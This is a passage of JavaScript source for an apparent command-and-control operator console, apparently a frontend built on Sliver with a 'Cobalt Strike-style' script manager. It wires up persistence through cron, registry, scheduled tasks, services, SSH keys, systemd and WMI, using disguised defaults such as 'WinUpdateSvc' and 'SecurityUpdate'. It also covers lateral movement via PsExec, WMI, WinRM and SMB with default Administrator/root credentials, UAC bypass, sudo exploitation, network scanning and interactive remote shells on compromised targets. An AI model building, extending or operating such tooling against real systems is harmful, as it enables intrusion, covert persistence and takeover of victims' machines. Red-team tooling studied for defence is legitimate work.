      return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
    }
    case 'persist': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'cron') { const r = await App().ScriptPersistCron(id, args.slice(1).join(' ')); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      if (sub === 'reg') { const r = await App().ScriptPersistRegRun(id, args[2]||'', args[1]||''); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      if (sub === 'schtask') { const r = await App().ScriptPersistSchedTask(id, args[2]||'', args[1]||''); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      if (sub === 'service') { const r = await App().ScriptPersistService(id, args[2]||'', args[1]||''); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      if (sub === 'ssh-key') { const r = await App().ScriptPersistSSHKey(id, args.slice(1).join(' '), 'root'); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      if (sub === 'systemd') { const r = await App().ScriptPersistSystemd(id, args[1]||'', args[2]||''); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      if (sub === 'wmi') { const r = await App().ScriptPersistWMI(id, args[1]||''); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      if (sub === 'startup') { const r = await App().ScriptPersistStartup(id, args[1]||''); return appendOut(id, r.output||r.error, r.error?'err':'out', true); }
      return appendOut(id, 'usage: persist cron|reg|schtask|service|ssh-key|systemd|wmi|startup [args]', 'err');
    }
    case 'scan': {
      const subnet = args[0] || '192.168.50';
      const ports = args.slice(1).join(' ') || '22 445 3306 2375 3000 8080';
      appendOut(id, `[*] Scanning ${subnet}.0/24 ports: ${ports}...`, 'pending');
      const r = await App().ScriptNetworkScan(id, subnet, ports);
      return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
    }
    default: {
      // Server/panel commands are not session commands — guide instead of
      // silently running them in cmd.exe.
      const serverCmds = { sessions:1, beacons:1, jobs:1, listeners:1, generate:1, profiles:1, builds:1, 'implant-builds':1, operators:1, hosts:1, use:1, background:1, players:1, 'new-operator':1 };
      if (serverCmds[cmd]) {
        return appendOut(id, `[!] '${cmd}' is a server/management command — use the toolbar at the top (this console runs commands on the target). Type 'help' for session commands, or 'shell ${raw}' to force an OS shell.`, 'err');
      }
      // Otherwise run it in the target's OS shell (cmd.exe / /bin/sh).
      const shellCmd = cmd === 'shell' ? args.join(' ') : raw;
      if (!shellCmd.trim()) return;
      const r = await App().ExecuteCommand(id, shellCmd).catch(e => ({ error: String(e) }));
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      if (r.stdout) appendOut(id, r.stdout.trimEnd(), 'out', true);
      if (r.stderr) appendOut(id, r.stderr.trimEnd(), 'err', true);
      if (r.status && r.status !== 0) appendOut(id, `[exit ${r.status}]`, 'err');
      return;
    }
  }
}

// pollBeaconResult polls the beacon task queue until the given task completes,
// then prints its output. Non-blocking — the console stays usable meanwhile.
// It uses the task LIST to detect state (reliable), then fetches the full body
// via GetBeaconTaskResult only once the task is completed.
function pollBeaconResult(id, taskId, tries = 0) {
  if (!openTabs[id]) return;               // tab closed — stop
  if (tries > 120) { appendOut(id, `[*] task ${taskId.slice(0,8)} still pending — the beacon has not checked in yet (interval/jitter). Use 'tasks' to check later.`, 'pending'); return; }
  setTimeout(async () => {
    const tasks = await App().GetBeaconTasks(id).catch(() => null);
    if (!tasks) { pollBeaconResult(id, taskId, tries + 1); return; }
    const t = tasks.find(x => x.id === taskId);
    if (!t) { pollBeaconResult(id, taskId, tries + 1); return; }
    if (t.state === 'completed') {
      const full = await App().GetBeaconTaskResult(taskId).catch(() => null);
      appendOut(id, `[+] task ${taskId.slice(0,8)} completed`, 'ok');
      const response = ((full && full.response) || t.response || '').trimEnd();
      if (response) appendOut(id, response, 'out', true);
      else appendOut(id, '(no output)', 'info');
    } else if (t.state === 'failed' || t.state === 'canceled') {
      appendOut(id, `[error] task ${t.state}`, 'err');
    } else {
      pollBeaconResult(id, taskId, tries + 1);
    }
  }, 3000);
}

function resolveBeaconTask(tasks, ref) {
  const value = String(ref || '').trim().toLowerCase();
  if (!value) return { error: 'task id is required' };
  const all = Array.isArray(tasks) ? tasks : [];
  const exact = all.filter(task => String(task.id || '').toLowerCase() === value);
  if (exact.length === 1) return { task: exact[0] };
  const matches = all.filter(task => String(task.id || '').toLowerCase().startsWith(value));
  if (matches.length === 1) return { task: matches[0] };
  if (!matches.length) return { error: `no beacon task matches ${ref}` };
  return { error: `task id ${ref} is ambiguous (${matches.length} matches)` };
}

async function fetchBeaconTask(id, ref) {
  const tasks = await App().GetBeaconTasks(id).catch(e => { appendOut(id, `[error] ${e}`, 'err'); return null; });
  if (!tasks) return;
  const resolved = resolveBeaconTask(tasks, ref);
  if (resolved.error) return appendOut(id, `[error] ${resolved.error}\nusage: tasks fetch <id>`, 'err');
  const task = await App().GetBeaconTaskResult(resolved.task.id).catch(e => { appendOut(id, `[error] ${e}`, 'err'); return null; });
  if (!task) return;
  appendOut(id, `Task: ${task.id}\nState: ${task.state || resolved.task.state || 'unknown'}\nDescription: ${task.description || resolved.task.description || '(none)'}\nCreated: ${task.createdAt || resolved.task.createdAt || '-'}\nCompleted: ${task.completedAt || resolved.task.completedAt || '-'}`, 'info');
  if (task.response) appendOut(id, task.response, 'out', true);
  else appendOut(id, task.state === 'completed' ? '(no output)' : '(no output yet)', 'info');
}

async function cancelBeaconTask(id, ref) {
  const tasks = await App().GetBeaconTasks(id).catch(e => { appendOut(id, `[error] ${e}`, 'err'); return null; });
  if (!tasks) return;
  const resolved = resolveBeaconTask(tasks, ref);
  if (resolved.error) return appendOut(id, `[error] ${resolved.error}\nusage: tasks cancel <id>`, 'err');
  if (resolved.task.state !== 'pending') {
    return appendOut(id, `[error] task ${resolved.task.id.slice(0,8)} is ${resolved.task.state || 'not pending'}; only queued tasks can be canceled`, 'err');
  }
  const err = await App().CancelBeaconTask(resolved.task.id).then(() => null).catch(e => String(e));
  if (err) return appendOut(id, `[error] ${err}`, 'err');
  appendOut(id, `[+] task ${resolved.task.id.slice(0,8)} canceled`, 'ok');
}

async function handleBeaconTasks(id, args) {
  const sub = String((args && args[0]) || '').toLowerCase();
  if (!sub) return showTasks(id);
  if (sub === 'fetch') return fetchBeaconTask(id, (args || [])[1]);
  if (sub === 'cancel') return cancelBeaconTask(id, (args || [])[1]);
  return appendOut(id, 'usage: tasks | tasks fetch <id> | tasks cancel <id>', 'err');
}

async function showTasks(id) {
  const tasks = await App().GetBeaconTasks(id).catch(e => { appendOut(id, `[error] ${e}`, 'err'); return null; });
  if (!tasks) return;
  if (!tasks.length) { appendOut(id, '[*] no tasks in queue', 'info'); return; }
  let out = 'ID        State       Created   Completed  Description\n';
  out +=    '--------  ----------  --------  ---------  -----------\n';
  tasks.forEach(t => {
    out += `${(t.id||'').slice(0,8).padEnd(10)}${(t.state||'').padEnd(12)}${(t.createdAt||'').padEnd(10)}${(t.completedAt||'').padEnd(11)}${t.description||''}\n`;
  });
  out += '\nUse: tasks fetch <id> | tasks cancel <id>  (cancel only applies to pending tasks)';
  appendOut(id, out, 'info');
}

async function handleServiceCommand(id, args) {
  const sub = String((args && args[0]) || '').toLowerCase();
  const name = String((args && args[1]) || '').trim();
  if (sub === 'detail' || sub === 'info') {
    if (!name) return appendOut(id, 'usage: services detail <name>', 'err');
    const detail = await App().ServiceDetail(id, '', name);
    return appendOut(id, [
      `Name:        ${detail.name}`,
      `Display:     ${detail.displayName}`,
      `Status:      ${detail.status}`,
      `Startup:     ${detail.startupType}`,
      `Account:     ${detail.account}`,
      `BinPath:     ${detail.binPath}`,
      `Description: ${detail.description}`,
    ].join('\n'), 'info');
  }
  if (sub === 'start') {
    if (!name) return appendOut(id, 'usage: services start <name>', 'err');
    await App().StartServiceByName(id, '', name);
    return appendOut(id, `[+] service ${name} start requested`, 'ok');
  }
  if (sub === 'stop') {
    if (!name) return appendOut(id, 'usage: services stop <name>', 'err');
    await App().StopService(id, '', name);
    return appendOut(id, `[+] service ${name} stop requested`, 'ok');
  }
  if (sub === 'remove' || sub === 'rm') {
    if (!name) return appendOut(id, 'usage: services remove <name>', 'err');
    const confirmed = await uiConfirm(`Remove service ${name}? This cannot be undone.`, { title: 'Remove Service', okLabel: 'Remove', danger: true });
    if (!confirmed) return;
    await App().RemoveService(id, '', name);
    return appendOut(id, `[+] service ${name} removed`, 'ok');
  }
  const services = await App().ListServices(id);
  const lines = ['STATUS      NAME                           DISPLAY'];
  services.forEach(service => {
    lines.push(`${(service.status || '').padEnd(12)}${(service.name || '').slice(0,30).padEnd(31)}${service.displayName || ''}`);
  });
  lines.push('', 'Use: services detail|start|stop|remove <name>');
  appendOut(id, lines.join('\n'), 'info');
}

function formatExecuteChildren(children) {
  if (!Array.isArray(children) || !children.length) return '[*] no tracked background execute children';
  const lines = ['PID    STATE   EXIT  STARTED              COMMAND'];
  children.forEach(child => {
    const state = child.state || (child.exited ? 'exited' : 'running');
    const exit = state === 'exited' ? String(child.exitCode) : '-';
    const command = [child.path, ...(child.args || [])].filter(Boolean).join(' ');
    lines.push(`${String(child.pid).padEnd(7)}${state.padEnd(8)}${exit.padEnd(6)}${String(child.started || '-').padEnd(21)}${command}`);
    if (child.stdout && child.stdout.trim()) {
      lines.push('  stdout:');
      child.stdout.trimEnd().split('\n').forEach(line => lines.push(`    ${line}`));
    }
    if (child.stderr && child.stderr.trim()) {
      lines.push('  stderr:');
      child.stderr.trimEnd().split('\n').forEach(line => lines.push(`    ${line}`));
    }
    if (child.error && child.error.trim()) {
      lines.push('  error:');
      child.error.trimEnd().split('\n').forEach(line => lines.push(`    ${line}`));
    }
  });
  return lines.join('\n');
}

async function showExecuteChildren(id, kind) {
  appendOut(id, '[*] querying tracked background execute children...', 'pending');
  let children;
  try {
    children = await App().ExecuteChildren(id, kind === 'beacon');
  } catch (e) {
    return appendOut(id, `[error] ${e}`, 'err');
  }
  if (!children || !children.length) return appendOut(id, '[*] no tracked background execute children', 'info');
  appendOut(id, formatExecuteChildren(children), 'out', true);
}

function fmtSize(b) { if (!b) return '0B'; if (b<1024) return b+'B'; if (b<1048576) return (b/1024).toFixed(1)+'K'; return (b/1048576).toFixed(1)+'M'; }
function appendImg(id, dataUrl) {
  const out = document.getElementById(`cout-${id}`); if (!out) return;
  const img = document.createElement('img'); img.src = dataUrl;
  img.style.cssText = 'max-width:100%;border:1px solid var(--border);border-radius:4px;margin:6px 0;display:block;';
  out.appendChild(img); out.scrollTop = out.scrollHeight;
}
function appendOut(id, text, cls, raw = false) {
  const out = document.getElementById(`cout-${id}`); if (!out) return;
  const s = document.createElement('span'); s.className = cls||'out'; s.textContent = text + '\n';
  if (raw) s.dataset.noI18n = '';
  out.appendChild(s); out.scrollTop = out.scrollHeight;
}

// ── Interactive shell (real-time PTY over a tunnel) ─────────────────────────
// Each tunnel owns one streaming decoder so split multibyte characters survive
// chunk boundaries. Operator input remains UTF-8 in encodeB64 below.
const shellDecoders = new Map();
function base64ToBytes(b64) {
  const binary = atob(b64);
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
  return bytes;
}
function createShellDecoder(encoding) {
  try { return new TextDecoder(encoding || 'utf-8'); }
  catch (e) { return new TextDecoder('utf-8'); }
}
function decodeShellData(tunnelID, b64) {
  const decoder = shellDecoders.get(tunnelID);
  return decoder ? decoder.decode(base64ToBytes(b64), { stream: true }) : '';
}
function flushShellDecoder(tunnelID) {
  const decoder = shellDecoders.get(tunnelID);
  shellDecoders.delete(tunnelID);
  return decoder ? decoder.decode() : '';
}
// Opens as a pinned docked tab (named by machine), like the per-agent console
// and server console — not a floating popup.
async function openInteractiveShell(agentId, obj) {
  const host = obj ? (obj.hostname || obj.id.slice(0,8)) : agentId;
  const isWin = obj && (obj.os||'').toLowerCase().includes('windows');
  let encoding = 'utf-8';
  try { encoding = await App().GetSessionTextEncoding(agentId) || 'utf-8'; }
  catch (e) { /* unavailable target metadata uses the UTF-8 default */ }
  let tid;
  try {
    tid = await App().StartInteractiveShell(agentId, '', !isWin);  // '' = implant default shell
  } catch (e) {
    return appendOut(agentId, `[error] could not start shell: ${e}`, 'err');
  }

  // Start only creates the backend stream. Install decoder and listeners before
  // the explicit ready call allows its relay to emit the first output or close.
  const dockId = `shell-${tid}`;
  shellDecoders.set(tid, createShellDecoder(encoding));
  const evtOut = `sliver:shell:${tid}`, evtClose = `sliver:shell-closed:${tid}`;
  // Register as a shell tab so closeTab() can tear the tunnel down.
  openTabs[dockId] = { kind: 'shell', tid, evtOut, evtClose };
  document.getElementById('empty-interact')?.remove();

  // Tab: named by machine, with a shell glyph.
  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = dockId;
  tab.innerHTML = `<span data-no-i18n>▸ ${esc(host)}</span><span class="close-x" data-cid="${dockId}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(dockId); });
  document.getElementById('interact-tabs').appendChild(tab);

  // Panel: streaming output + input line.
  const outId = `sh-out-${tid}`, inId = `sh-in-${tid}`;
  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${dockId}`;
  panel.innerHTML =
    `<pre id="${outId}" class="shell-out"><span class="info">[*] interactive shell on ${esc(host)} — type 'exit' or close the tab to end.\n</span></pre>
     <input id="${inId}" class="shell-in" placeholder="type a command and press Enter…" autocomplete="off" spellcheck="false"/>`;
  document.getElementById('interact-panels').appendChild(panel);

  const outEl = document.getElementById(outId), inEl = document.getElementById(inId);
  const append = (t, raw = false) => {
    if (!outEl) return;
    if (raw) {
      const span = document.createElement('span');
      span.dataset.noI18n = '';
      span.textContent = t;
      outEl.appendChild(span);
    } else {
      outEl.appendChild(document.createTextNode(t));
    }
    outEl.scrollTop = outEl.scrollHeight;
  };
  const onData = b64 => { try { const text = decodeShellData(tid, b64); if (text) append(text, true); } catch(e){} };
  const onClose = () => {
    const flushed = flushShellDecoder(tid);
    if (flushed) append(flushed, true);
    append('\n[*] shell closed\n');
    if (inEl) inEl.disabled = true;
    if (window.runtime){ window.runtime.EventsOff(evtOut); window.runtime.EventsOff(evtClose); }
  };
  if (window.runtime) {
    window.runtime.EventsOn(evtOut, onData);
    window.runtime.EventsOn(evtClose, onClose);
    App().StartInteractiveShellStream(tid).catch(e => {
      append(`\n[shell stream error] ${e}\n`);
      onClose();
    });
  }
  if (inEl) {
    inEl.addEventListener('keydown', async e => {
      if (e.key !== 'Enter') return;
      const line = inEl.value; inEl.value = '';
      if (line.trim() === 'exit') { await App().StopInteractiveShell(tid).catch(()=>{}); onClose(); return; }
      await App().SendShellData(tid, encodeB64(line + '\n')).catch(err => append(`\n[send error] ${err}\n`));
    });
  }
  activateTab(dockId);
  setTimeout(() => inEl && inEl.focus(), 30);
}
// UTF-8 base64 helper for operator shell input.
function encodeB64(str){ return btoa(unescape(encodeURIComponent(str))); }

// ── Toolbar nav (views in bottom panel for non-agent views) ────────────────
const TOOLBAR_MORE_VIEWS = new Set(['profiles', 'events', 'loot', 'creds', 'hosts', 'operators', 'scripts', 'iocs', 'report', 'c2profiles']);
const toolbarMoreBtn = document.getElementById('toolbar-more-btn');
const toolbarMoreMenu = document.getElementById('toolbar-more-menu');
let activeToolbarView = '';

function toolbarViewButtons() {
  return document.querySelectorAll('.tb-btn[data-view]');
}
function setToolbarMoreOpen(open) {
  if (!toolbarMoreBtn || !toolbarMoreMenu) return;
  if (open) {
    const rect = toolbarMoreBtn.getBoundingClientRect();
    const width = 210;
    toolbarMoreMenu.style.left = `${Math.max(6, Math.min(rect.left, (window.innerWidth || 1024) - width - 6))}px`;
    toolbarMoreMenu.style.top = `${rect.bottom + 4}px`;
  }
  toolbarMoreMenu.classList.toggle('hidden', !open);
  toolbarMoreBtn.setAttribute('aria-expanded', open ? 'true' : 'false');
  toolbarMoreBtn.classList.toggle('active', open || TOOLBAR_MORE_VIEWS.has(activeToolbarView));
}
toolbarMoreBtn?.addEventListener('click', event => {
  event.stopPropagation();
  setToolbarMoreOpen(toolbarMoreMenu.classList.contains('hidden'));
});
document.addEventListener('click', event => {
  if (!toolbarMoreMenu?.classList.contains('hidden') && !event.target.closest('.toolbar-more-wrap')) setToolbarMoreOpen(false);
});
document.addEventListener('keydown', event => {
  if (event.key === 'Escape' && !toolbarMoreMenu?.classList.contains('hidden')) setToolbarMoreOpen(false);
});

document.querySelectorAll('.tb-btn[data-view]').forEach(btn => {
  btn.addEventListener('click', () => {
    const view = btn.dataset.view;
    activeToolbarView = view;
    toolbarViewButtons().forEach(b => b.classList.remove('active'));
    btn.classList.add('active');
    setToolbarMoreOpen(false);
    if (view === 'sessions' || view === 'beacons') { hideModal(); setAgentFilter(view === 'sessions' ? 'session' : 'beacon'); return; }
    if (view === 'listeners') openListenersPanel();
    if (view === 'websites') openWebsitesPanel();
    if (view === 'generate') openGeneratePanel();
    if (view === 'builds') openBuildsPanel();
    if (view === 'profiles') openProfilesPanel();
    if (view === 'events') openEventsPanel();
    if (view === 'loot') openLootPanel();
    if (view === 'creds') openCredsPanel();
    if (view === 'hosts') openHostsPanel();
    if (view === 'operators') openOperatorsPanel();
    if (view === 'scripts') openScriptsPanel();
    if (view === 'extensions') openExtensionsPanel();
    if (view === 'iocs') openIOCPanel();
    if (view === 'report') exportReport();
    if (view === 'c2profiles') openC2ProfileEditor();
  });
});

// ── View panels (open in bottom interaction area) ──────────────────────────
// Config views (Generate, Listeners, Builds, Profiles, Events, Loot, Operators)
// render in a centered modal window rather than the cramped bottom console.
function openViewPanel(id, title, content) {
  document.getElementById('modal-title').textContent = title;
  const body = document.getElementById('modal-body');
  body.classList.remove('gen-modal-body', 'lis-modal-body', 'web-modal-body', 'builds-modal-body', 'scripts-modal-body', 'file-reader-body', 'geoip-modal-body', 'profiles-modal-body', 'c2-modal-body', 'extensions-modal-body');
  const modal = document.querySelector('.modal');
  modal.classList.toggle('lis-modal', id === '_listeners');
  modal.classList.toggle('web-modal', id === '_websites');
  modal.classList.toggle('builds-modal', id === '_builds');
  modal.classList.toggle('scripts-modal', id === 'scripts');
  modal.classList.toggle('file-reader-modal', id === '_file_reader');
  modal.classList.toggle('geoip-modal', id === '_geoip');
  modal.classList.toggle('profiles-modal', id === '_profiles');
  modal.classList.toggle('extensions-modal', id === 'extensions');
  modal.classList.toggle('c2-modal', id === 'c2profiles');
  body.classList.toggle('profiles-modal-body', id === '_profiles');
  body.classList.toggle('extensions-modal-body', id === 'extensions');
  body.classList.toggle('c2-modal-body', id === 'c2profiles');
  body.classList.toggle('geoip-modal-body', id === '_geoip');
  body.innerHTML = content;
  document.getElementById('modal-overlay').classList.remove('hidden');
}
function hideModal() { document.getElementById('modal-overlay').classList.add('hidden'); geoIPDismiss(); }
document.getElementById('modal-close').addEventListener('click', hideModal);

// ── Script Manager Panel (Cobalt Strike-style lateral movement / privesc / persistence) ──
// ── Script Manager Panel (Cobalt Strike-style lateral movement / privesc / persistence) ──
async function openScriptsPanel() {
  const scripts = await App().ListScripts().catch(() => []);
  const sessions = allSessions.filter(s => s.id);

  // Group by category
  const cats = {};
  scripts.forEach(s => {
    if (!cats[s.category]) cats[s.category] = [];
    cats[s.category].push(s);
  });

  let sessionOpts = '<option value="">-- Select Pivot Session --</option>';
  sessions.forEach(s => {
    sessionOpts += `<option value="${s.id}" data-no-i18n>${s.hostname || s.id.slice(0,8)} (${s.remoteAddress})</option>`;
  });

  let html = `<div class="scripts-panel">
    <div class="scr-top-bar">
      <div style="flex:1">
        <label style="color:var(--cyan);font-size:11px;font-weight:700;letter-spacing:0.6px;text-transform:uppercase">PIVOT SESSION</label>
        <select id="scr-session" class="scr-input">${sessionOpts}</select>
      </div>
    </div>

    <div class="scr-main-layout">
      <!-- Left Pane: Categories & Recipe Form -->
      <div class="scr-left-pane">
        <!-- Parameter / Action Card -->
        <div id="scr-param-card" class="scr-param-card" style="display:none">
          <h3 id="scr-card-title"></h3>
          <p id="scr-card-desc"></p>
          <div id="scr-form-grid" class="scr-form-grid"></div>
          <div class="scr-actions">
            <button id="scr-btn-preview" class="scr-action-btn scr-btn-preview">Preview / Dry-Run</button>
            <button id="scr-btn-exec" class="scr-action-btn scr-btn-exec">Execute Script</button>
          </div>
        </div>

        <!-- Script Categories Grid -->
        <div class="scr-categories">`;

  for (const [cat, items] of Object.entries(cats)) {
    html += `<div class="scr-cat"><h4>${cat}</h4><div class="scr-btns">`;
    items.forEach(s => {
      const attckBadge = s.attck ? `<span class="badge-attck" data-no-i18n>${esc(s.attck)}</span>` : '';
      const opsecClass = (s.opsec || 'low').toLowerCase();
      const opsecBadge = s.opsec ? `<span class="badge-opsec opsec-${opsecClass}" data-no-i18n>${esc(s.opsec)}</span>` : '';
      html += `<button class="scr-btn" data-method="${esc(s.method)}" title="${esc(s.description)}">
        <span>${esc(s.name)}</span> ${attckBadge} ${opsecBadge}
      </button>`;
    });
    html += `</div></div>`;
  }

  html += `  </div>
      </div>

      <!-- Right Pane: Output / Preview Console -->
      <div class="scr-right-pane">
        <div class="scr-output-wrap">
          <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px">
            <label style="color:var(--cyan);font-size:11px;font-weight:700;letter-spacing:0.6px;text-transform:uppercase">CONSOLE OUTPUT / PREVIEW</label>
            <button class="btn small" onclick="document.getElementById('scr-output').removeAttribute('data-no-i18n');document.getElementById('scr-output').textContent='Select a script and click Preview or Execute...';">Clear</button>
          </div>
          <pre id="scr-output" class="scr-output">Select a script recipe on the left to configure parameters and run...</pre>
        </div>
      </div>
    </div>
  </div>`;

  openViewPanel('scripts', 'Script Manager', html);

  // Script selection state
  let currentScript = null;

  const scriptMap = {};
  scripts.forEach(s => { scriptMap[s.method] = s; });

  const paramCard = document.getElementById('scr-param-card');
  const cardTitle = document.getElementById('scr-card-title');
  const cardDesc = document.getElementById('scr-card-desc');
  const formGrid = document.getElementById('scr-form-grid');
  const btnPreview = document.getElementById('scr-btn-preview');
  const btnExec = document.getElementById('scr-btn-exec');
  const out = document.getElementById('scr-output');
  const showGuiOutput = text => { delete out.dataset.noI18n; out.textContent = text; };
  const showRawOutput = text => { out.dataset.noI18n = ''; out.textContent = text; };

  function selectScript(method) {
    const s = scriptMap[method];
    if (!s) return;
    currentScript = s;

    // Update active button state
    document.querySelectorAll('.scr-btn').forEach(b => {
      b.classList.toggle('active', b.dataset.method === method);
    });

    // Header info
    const attckBadge = s.attck ? `<span class="badge-attck" data-no-i18n>${esc(s.attck)}</span>` : '';
    const opsecClass = (s.opsec || 'low').toLowerCase();
    const opsecBadge = s.opsec ? `<span class="badge-opsec opsec-${opsecClass}"><span data-no-i18n>${esc(s.opsec)}</span> <span>Noise</span></span>` : '';
    cardTitle.innerHTML = `${esc(s.name)} ${attckBadge} ${opsecBadge}`;
    cardDesc.textContent = s.description;

    // Build parameter form fields
    formGrid.innerHTML = '';
    if (s.params && s.params.length > 0) {
      s.params.forEach(p => {
        const field = document.createElement('div');
        let inputHtml = '';
        if (p.type === 'select') {
          const optsHtml = (p.options || []).map(o => `<option value="${esc(o)}" ${o === p.default ? 'selected' : ''}>${esc(o)}</option>`).join('');
          inputHtml = `<select id="scr-field-${esc(p.name)}" class="scr-input">${optsHtml}</select>`;
        } else {
          const inputType = p.type === 'password' ? 'password' : (p.type === 'number' ? 'number' : 'text');
          const val = p.default || '';
          const ph = p.placeholder || '';
          inputHtml = `<input id="scr-field-${esc(p.name)}" type="${inputType}" class="scr-input" value="${esc(val)}" placeholder="${esc(ph)}" />`;
        }
        field.innerHTML = `<label style="color:var(--muted);font-size:11px;font-weight:600;text-transform:uppercase">${esc(p.label)} ${p.required ? '<span style="color:var(--accent)">*</span>' : ''}</label>${inputHtml}`;
        formGrid.appendChild(field);
      });
    } else {
      formGrid.innerHTML = '<div style="color:var(--muted);font-size:11.5px;grid-column:1/-1">No extra parameters required. Click Preview or Execute to run on the selected pivot session.</div>';
    }

    paramCard.style.display = 'block';
  }

  function getParamMap() {
    if (!currentScript) return {};
    const map = {};
    if (currentScript.params) {
      currentScript.params.forEach(p => {
        const el = document.getElementById(`scr-field-${p.name}`);
        if (el) map[p.name] = el.value;
      });
    }
    return map;
  }

  // Bind category button clicks
  document.querySelectorAll('.scr-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      selectScript(btn.dataset.method);
    });
  });

  // Select first script by default if available
  if (scripts.length > 0) {
    selectScript(scripts[0].method);
  }

  // Preview button handler
  btnPreview.addEventListener('click', async () => {
    if (!currentScript) return;
    const sid = document.getElementById('scr-session').value;
    if (!sid) { showGuiOutput('[!] Select a pivot session first'); return; }

    showGuiOutput(`[*] Generating dry-run preview for ${currentScript.name}...`);
    btnPreview.disabled = true;
    try {
      const pmap = getParamMap();
      const res = await App().ScriptPreview(sid, currentScript.method, pmap);
      if (res.error) {
        showGuiOutput(`[ERROR] ${res.error}`);
        out.style.color = 'var(--accent)';
      } else {
        showRawOutput(res.output);
        out.style.color = 'var(--cyan)';
      }
    } catch (e) {
      showGuiOutput(`[ERROR] ${String(e)}`);
      out.style.color = 'var(--accent)';
    }
    btnPreview.disabled = false;
    out.scrollTop = 0;
  });

  // Execute button handler
  btnExec.addEventListener('click', async () => {
    if (!currentScript) return;
    const sid = document.getElementById('scr-session').value;
    if (!sid) { showGuiOutput('[!] Select a pivot session first'); return; }

    const method = currentScript.method;
    const pmap = getParamMap();

    showGuiOutput(`[*] Executing ${currentScript.name}...`);
    btnExec.disabled = true;

    let result;
    try {
      switch (method) {
        case 'ScriptSpawnLocal':
          result = await App().ScriptSpawnLocal(sid, pmap.targetOS || 'windows', pmap.arch || 'amd64', pmap.profileName || '');
          if (!result.error) renderGraph();
          break;
        case 'ScriptSSHDeploy':
          result = await App().ScriptSSHDeploy(sid, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '', pmap.beaconPath || '');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptSpawnLinux':
          result = await App().ScriptSpawnLinux(sid, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '', pmap.listenerURL || '');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptSSHExecSimple':
          result = await App().ScriptSSHExecSimple(sid, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '', pmap.command || 'id');
          break;
        case 'ScriptSSHCheck':
          result = await App().ScriptSSHCheck(sid, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '');
          break;
        case 'ScriptSpawnWindows':
          result = await App().ScriptSpawnWindows(sid, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.listenerURL || '');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptPsExec':
          result = await App().ScriptPsExec(sid, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.beaconPath || '');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptWMIExec':
          result = await App().ScriptWMIExec(sid, pmap.targetHost || '', 135, pmap.user || 'Administrator', pmap.pass || '', pmap.command || 'whoami');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptWinRMExec':
          result = await App().ScriptWinRMExec(sid, pmap.targetHost || '', 5985, pmap.user || 'Administrator', pmap.pass || '', pmap.command || 'whoami; hostname');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptSCDeploy':
          result = await App().ScriptSCDeploy(sid, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.beaconPath || '');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptSMBUploadExec':
          result = await App().ScriptSMBUploadExec(sid, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.beaconPath || '');
          if (!result.error) { recordJump(sid, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptPrivescCheck':
          result = await App().ScriptPrivescCheck(sid);
          break;
        case 'ScriptSudoExploit':
          result = await App().ScriptSudoExploit(sid, pmap.method || 'find');
          break;
        case 'ScriptWinPrivescCheck':
          result = await App().ScriptWinPrivescCheck(sid);
          break;
        case 'ScriptTokenImpersonate':
          result = await App().ScriptTokenImpersonate(sid, pmap.targetUser || '');
          break;
        case 'ScriptGetSystem':
          result = await App().ScriptGetSystem(sid, pmap.profile || '');
          break;
        case 'ScriptUACBypass':
          result = await App().ScriptUACBypass(sid, pmap.beaconPath || '');
          break;
        case 'ScriptPersistCron':
          result = await App().ScriptPersistCron(sid, pmap.cronLine || '');
          break;
        case 'ScriptPersistSSHKey':
          result = await App().ScriptPersistSSHKey(sid, pmap.pubKey || '', pmap.targetUser || 'root');
          break;
        case 'ScriptPersistSystemd':
          result = await App().ScriptPersistSystemd(sid, pmap.serviceName || 'system-update', pmap.execPath || '/tmp/.svc');
          break;
        case 'ScriptPersistRegRun':
          result = await App().ScriptPersistRegRun(sid, pmap.beaconPath || '', pmap.name || 'SecurityUpdate');
          break;
        case 'ScriptPersistSchedTask':
          result = await App().ScriptPersistSchedTask(sid, pmap.beaconPath || '', pmap.taskName || '');
          break;
        case 'ScriptPersistService':
          result = await App().ScriptPersistService(sid, pmap.beaconPath || '', pmap.svcName || 'WinUpdateSvc');
          break;
        case 'ScriptPersistWMI':
          result = await App().ScriptPersistWMI(sid, pmap.beaconPath || '');
          break;
        case 'ScriptPersistStartup':
          result = await App().ScriptPersistStartup(sid, pmap.beaconPath || '');
